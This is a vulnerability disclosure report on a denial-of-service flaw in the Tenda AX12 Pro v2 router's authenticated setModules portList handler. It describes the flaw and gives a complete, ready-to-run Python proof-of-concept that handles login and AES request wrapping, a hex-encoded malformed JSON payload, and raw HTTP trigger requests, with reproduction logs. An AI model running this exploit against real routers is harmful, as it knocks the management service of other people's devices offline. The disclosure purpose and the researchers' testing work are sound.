# Tenda AX12 Pro v2 - Denial of Service via Improper Input Validation in setModules (portList)

### Information

Vendor: Tenda

Affected Product: AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router)

Affected Firmware Version: V16.03.49.44_cn (hardware version V2.0)

Vendor Homepage: https://www.tenda.com.cn/

Vendor Contact Information: Product Security Incident Response Team (PSIRT): productsecure@tenda.cn (PGP supported; official Product Security Advisory page: https://old.tendacn.com/page/securityadvisory)

![Vendor contact information](images/00_vendor_contact.png)

Affected Component: Authenticated HTTP management service (TCP/80), POST /;stok=<token>/goform/setModules?modules=portList

### Description

Tenda AX12 Pro v2 router firmware V16.03.49.44_cn (hardware version V2.0) contains an improper input validation vulnerability in the authenticated HTTP management interface for the portList configuration module. Insufficient validation of malformed request body input or oversized values supplied to the portList[0].intranetIP parameter in setModules requests disrupts the HTTP management service. An authenticated attacker with access to the web management interface can exploit this issue to cause a denial of service, and repeated requests may result in sustained service unavailability.

### Exploit Demo

**Prerequisites**
- Target: Tenda AX12 Pro v2, hardware version V2.0, firmware V16.03.49.44_cn, with the authenticated HTTP management service reachable on TCP/80.
- Valid administrator credentials for the web management interface.
- Direct network access to the web management interface for the PoC and the MSG requests.
- A power-cycle method to restore a known-good state after each trigger (and physical access to the WPS/RESET button where the trigger causes persistent failure).

**Device identification**

![Tenda AX12 Pro v2 device label](images/01_device_label.jpg)

The device label identifies the Tenda AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router, hardware version V2.0). Serial numbers, MAC addresses, and configuration secrets are pixelated.

![Tenda AX12 Pro v2 firmware and hardware version](images/02_firmware_version.png)

The router web interface reports software version V16.03.49.44_cn and hardware version V2.0.

**Confirmed trigger surface**

| # | Trigger form | Confirmed payload | Confirmed impact |
|---|---|---|---|
| 1 | Malformed raw JSON body in `POST /;stok=<token>/goform/setModules?modules=portList` | Recorded bodies of 448, 458, 521, 3780, and 5712 bytes; canonical 448-byte body (789-byte UTF-8 logical body) reproduced 3/3 | Connection closed without HTTP response; HTTP management unavailable for several seconds; power cycle restored service. |
| 2 | Oversized `portList[0].intranetIP` value | 1142 characters: U+00FF, U+00FE, then 1140 literal `A` characters (canonical, reproduced 3/3); 76-character repeating non-ASCII string; 442-character repeating address string; 9017 and 9144 `A` characters | Connection closed without HTTP response; HTTP management unavailable for several seconds; power cycle restored service. |

The issue was identified by authenticated HTTP fuzzing of `setModules` and confirmed by controlled single-parameter replay and manual reproduction. The malformed bodies were sent as raw JSON bytes without reserialization; the firmware request wrapper converts the Latin-1-decoded string to UTF-8, producing a 789-byte logical body from the 448-byte recorded payload. Variant 2 changes only `portList[0].intranetIP`; `portList[0].extranetPort` and `portList[0].intranetPort` did not reproduce.

**Screenshot evidence map:** Variant 1 (malformed JSON body) → no screenshot was captured; the manual terminal log is retained in the supporting materials. Variant 2 (oversized `portList[0].intranetIP`) → [03_poc_terminal_case2.png](images/03_poc_terminal_case2.png).

**Reproduction procedure**
1. Authenticate to the router management interface with `POST /login/Auth` and retain the returned `stok`, `sign`, and session cookie.
2. For the representative PoC, send `POST /;stok=<token>/goform/setModules?modules=portList` with `portList[0].intranetIP` set to U+00FF, U+00FE, then 1140 `A` characters (see MSG and PoC).
3. Observe that the connection closes without an HTTP response and that subsequent management requests fail or are temporarily unavailable.
4. For Variant 1, replace the logical body with the malformed 448-byte payload below.
5. Power-cycle the router to restore a known-good state.

**Variant 1 malformed body (448 recorded bytes, 789 UTF-8 bytes)**
```text
7b22706f72744c697374223a5b7b22696e7472616e65744950223a22fe808080808184f080819efc8080808182f0808182c1aac19675f88080818dfc80808080a2fe8080808080b2fe8080808080b3fc80808080a3f8808081b6f88080819ff08080a05cfc80808081a5f0808194e0819df8808080bbfc80808080b53a6ffe8080808081af024ac1abc1b2fe8080808081a2f8808081b6c0bef8808080bdfc8080808187e0818be0819df8808080a1fe808080808184c0a0c1b86cfc80808081adf08081affe8080808080b7f8808081b0fe8080808080bce0818efe80808080818ee08197fe808080808197c0a9e081aa65f08080b7fe8080808081bdf8808081aff08081a721f0808190c18df08081bd79fc80808081a5c1b4fc80808081abfc8080808186fc80808081aaf8808080aec1b0fc8080808194fc8080808191f8808081aff8808081acfc80808080bd6bc0bef88080818152fc80808080aafe8080808080a5f08080bbfe8080808080be5df08081a4fc80808080aae08199222c22696e7472616e6574506f7274223a2231323334222c2265787472616e6574506f7274223a2231323334222c2270726f746f636f6c223a22626f7468227d5d7d
```

**Verification and controls**
- Variant 1: all five retained malformed bodies (448, 458, 521, 3780, and 5712 bytes) matched the outage; the 448-byte canonical body reproduced in 3/3 controlled runs.
- Variant 2: all five retained values matched the outage; the 1142-character canonical value reproduced in 3/3 controlled runs.
- Attribution: each Variant 2 value changed only `portList[0].intranetIP`; all other fields remained at baseline. Variant 1 bodies were sent as raw JSON without reserialization.
- Negative checks: `portList[0].extranetPort` and `portList[0].intranetPort` did not reproduce. Baseline requests returned normal HTTP responses and health checks; a power cycle restored service after every run.
- No screenshot was captured for Variant 1; the manual terminal log is retained in the supporting materials.

**Manual reproduction evidence**

The capture and output excerpts below are from the actual human-run reproduction documented for this report; no screenshot or log content is synthesized. Local shell paths, private addresses, and session tokens are redacted.

**Variant 1 — Malformed raw JSON body**

No screenshot was captured for this variant; the following is the recorded manual terminal output:
```text
[1/4] Logged in; received session token and AES signing key
[2/4] Checking pre-trigger health...
[Health] before trigger: HTTP 302 (reachable)
[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=portList with a malformed raw JSON body (448 bytes) (789 UTF-8 bytes) <<<
[3/4] Trigger request ended with ConnectionError after 0.01 s
[Health] +1 s after trigger: ConnectionError (unavailable)
[Health] +5 s after trigger: HTTP 302 (reachable)
[Health] +10 s after trigger: HTTP 302 (reachable)
[Health] +15 s after trigger: HTTP 302 (reachable)
```

The manual session was executed twice with the same result. No image is attached for this variant because none was captured; the text log above is retained in the supporting materials.

**Variant 2 — Oversized `portList[0].intranetIP`**

Observed terminal output (excerpt from the manual reproduction record):
```text
[1/4] Logged in; received session token and AES signing key
[2/4] Checking pre-trigger health...
[Health] before trigger: HTTP 302 (reachable)
[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=portList with an oversized portList[0].intranetIP value (1142 characters) (1238 UTF-8 bytes) <<<
[3/4] Trigger request ended with ConnectionError after 0.01 s
[Health] +1 s after trigger: ConnectionError (unavailable)
[Health] +5 s after trigger: HTTP 302 (reachable)
[Health] +10 s after trigger: HTTP 302 (reachable)
[Health] +15 s after trigger: HTTP 302 (reachable)
```

![Manual reproduction terminal output for oversized portList.intranetIP](images/03_poc_terminal_case2.png)

*Manual PoC terminal output for Variant 2: the 1142-character `portList[0].intranetIP` request ends with `ConnectionError` after 0.01 seconds; the +1 second health check is unavailable, and the management interface returns HTTP 302 from +5 seconds onward.*

### POC

The following standalone Python 3 PoC reproduces the representative trigger. It requires `requests` and `pycryptodome`. Replace the placeholder target and credentials at the top of the script before execution.

```python
#!/usr/bin/env python3
"""Tenda AX12 Pro v2 portList.intranetIP denial-of-service PoC.

Authorized testing only. Replace the placeholder target and credential values before execution.
"""
import base64
import hashlib
import json
import time
import urllib.parse

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

TARGET_IP = "192.0.2.10"  # replace with the authorized router IP
TARGET_PORT = 80
USERNAME = "<USERNAME>"  # replace with the web-management username
PASSWORD = "<PASSWORD>"  # replace with the web-management password
REQUEST_INTERVAL = 1.0
AES_IV = b"EU5H62G9ICGRNI43"
TRIGGER_VALUE = "\u00ff\u00fe" + "A" * 1140  # 1142 characters
TRIGGER_BODY = json.dumps({"portList": [{"intranetIP": TRIGGER_VALUE, "intranetPort": "1234", "extranetPort": "1234", "protocol": "both"}]}, ensure_ascii=False, separators=(",", ":"))


def login():
    session = requests.Session()
    payload = json.dumps({
        "userName": USERNAME,
        "password": hashlib.md5(PASSWORD.encode("utf-8")).hexdigest().upper(),
    }, separators=(",", ":"))
    response = session.post(
        f"http://{TARGET_IP}:{TARGET_PORT}/login/Auth",
        data=payload,
        headers={"Content-Type": "application/json; charset=UTF-8"},
        timeout=5,
    )
    data = response.json()
    if data.get("errCode") not in (0, "0"):
        raise RuntimeError(f"login rejected: errCode={data.get('errCode')}")
    return session, urllib.parse.unquote(str(data["stok"])), str(data["sign"])


def wrap_body(sign, plaintext):
    cipher = AES.new(sign.encode("utf-8"), AES.MODE_CBC, AES_IV)
    encrypted = cipher.encrypt(pad(plaintext.encode("utf-8"), AES.block_size))
    return json.dumps({"data": base64.b64encode(encrypted).decode("ascii")}, separators=(",", ":"))


def health(label):
    try:
        response = requests.get(f"http://{TARGET_IP}:{TARGET_PORT}/", timeout=2, allow_redirects=False)
        reachable = response.status_code in (200, 301, 302, 401, 403)
        print(f"[Health] {label}: HTTP {response.status_code} ({'reachable' if reachable else 'unavailable'})")
        return reachable
    except requests.RequestException as exc:
        print(f"[Health] {label}: {type(exc).__name__} (unavailable)")
        return False


def main():
    print("[1/4] Checking pre-trigger health...")
    health("before trigger")
    session, stok, sign = login()
    print("[2/4] Logged in; received session token and AES signing key")
    time.sleep(REQUEST_INTERVAL)

    plaintext = TRIGGER_BODY
    wire_body = wrap_body(sign, plaintext)
    url = f"http://{TARGET_IP}:{TARGET_PORT}/;stok={stok}/goform/setModules?modules=portList"
    headers = {
        "Connection": "keep-alive",
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json; charset=UTF-8",
        "Referer": f"http://{TARGET_IP}/index.html",
    }
    print(f"[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=portList with oversized portList[0].intranetIP ({len(TRIGGER_VALUE)} characters; body {len(TRIGGER_BODY.encode('utf-8'))} UTF-8 bytes) <<<")
    started = time.time()
    try:
        response = session.post(url, data=wire_body, headers=headers, timeout=(3.05, 25))
        print(f"[3/4] Response: HTTP {response.status_code}, {len(response.content)} bytes after {time.time() - started:.2f} s")
    except requests.RequestException as exc:
        print(f"[3/4] Trigger request ended with {type(exc).__name__} after {time.time() - started:.2f} s")

    health_start = time.time()
    for delay in (1, 5, 10, 15):
        wait = delay - (time.time() - health_start)
        if wait > 0:
            time.sleep(wait)
        health(f"at +{delay} s after trigger")


if __name__ == "__main__":
    main()
    print("[INFO] If the device is unavailable, power-cycle it before continuing.")
```

### MSG

The placeholder sequences `<STOK>`, `<SIGN>`, `<COOKIE>`, `<USERNAME>`, `<PASSWORD>`, `<TARGET_IP>` replace dynamic or private values. For authenticated POST requests the firmware expects the logical JSON body to be AES-128-CBC/PKCS7 encrypted with the per-session `sign` key and sent as `{"data":"<base64>"}`; the PoC implements this wrapping. Angle-bracket placeholders are not sent literally.

Precondition - authenticate and obtain the session token, sign key, and session cookie (not the trigger):
```http
POST /login/Auth HTTP/1.1
Host: <TARGET_IP>
Content-Type: application/json; charset=UTF-8
Content-Length: <LOGIN_BODY_LENGTH>

{"userName":"<USERNAME>","password":"<UPPERCASE_MD5(PASSWORD)>"}
```

The response is HTTP 200 JSON containing `stok=<STOK>`, `sign=<SIGN>`, and `Set-Cookie: <COOKIE>`.

>>> TRIGGER REQUEST <<<
```http
POST /;stok=<STOK>/goform/setModules?modules=portList HTTP/1.1
Host: <TARGET_IP>
Connection: keep-alive
Content-Length: 1675
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Content-Type: application/json; charset=UTF-8
Referer: http://<TARGET_IP>/index.html
Cookie: <COOKIE>

{"data":"<BASE64(AES-128-CBC-PKCS7(LOGICAL_BODY, key=<SIGN>, IV=EU5H62G9ICGRNI43))>"}
```

The logical body contains U+00FF, U+00FE, then 1140 literal `A` characters in `portList[0].intranetIP` (1238 UTF-8 bytes):
```json
{"portList":[{"intranetIP":"<U+00FF><U+00FE><1140 literal A characters>","intranetPort":"1234","extranetPort":"1234","protocol":"both"}]}
```

### Credit

```text
CRFuzzer
```
